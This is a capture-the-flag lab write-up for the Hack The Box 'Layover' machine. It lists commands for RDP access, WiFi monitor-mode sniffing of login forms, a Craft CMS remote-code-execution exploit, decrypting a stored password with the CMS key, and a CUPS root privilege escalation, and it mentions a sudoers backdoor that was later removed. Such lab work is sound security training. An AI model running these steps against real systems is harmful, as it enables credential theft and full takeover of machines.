# Layover: Proof of Concept (Markdown)

**Scope:** Authorized HTB lab only. Target used: `10.129.185.250` (jumpbox `airside-ws01`), portal `10.13.37.10`, listener `10.10.16.14`. Replace with your assigned values. No secrets or flags are embedded.

## Phase 0: Connectivity
```bash
ip -brief addr | grep tun
ip route get <target_ip>
ping -c 3 <target_ip>
```

## Phase 1: RDP to jumpbox
Provided `contractor` credentials work on RDP (not SSH). FreeRDP 3.x may fail with xrdp; a portable `rdesktop` works:
```bash
printf 'yes\n' | rdesktop -u contractor -p '<lab-password>' <target_ip>
```

## Phase 2: WiFi capture
```bash
iw dev                                     # wlan2 managed, wlan3 free
nmcli device wifi rescan ifname wlan2
nmcli device wifi connect 'HTB International WiFi' ifname wlan2
iw phy phy3 interface add mon0 type monitor
ip link set mon0 up; iw dev mon0 set channel 6
timeout 40 tshark -i mon0 -a duration:35 -w /tmp/wifi.pcap -q
tshark -r /tmp/wifi.pcap -Y urlencoded-form -V | grep -A4 'Form item'
```

## Phase 3: Craft CMS RCE
```bash
python3 exploit.py -b http://portal.international.htb \
  -u <captured-user> -p '<captured-password>' -c 'id; hostname' \
  -H <jumpbox-wifi-ip> --listen-port 8888 -F
```

## Phase 4: Decrypt relay password
```php
<?php
require '/var/www/portal/vendor/autoload.php';
require '/var/www/portal/vendor/yiisoft/yii2/Yii.php';
$data = base64_decode('<blob from htbairways_settings>');
$s = new \yii\base\Security();
echo $s->decryptByKey($data, '<CRAFT_SECURITY_KEY>'), "\n";
```

## Phase 5: SSH and CUPS LPE
```bash
sshpass -p '<decrypted-password>' ssh <portal-user>@10.13.37.10
python3 poc.py                    # CVE-2026-34990
sudo -n id && sudo -n cat /root/root.txt
```

## Verification performed
RDP established; WiFi POST credentials captured; RCE returned `uid=33(www-data)`; decryption recovered SSH password; SSH user flag captured; CUPS PoC produced `uid=0(root)`; both flags valid 32-hex and saved locally.

## Cleanup
Removed sudoers backdoor and temporary scripts; terminated listeners and RDP sessions.
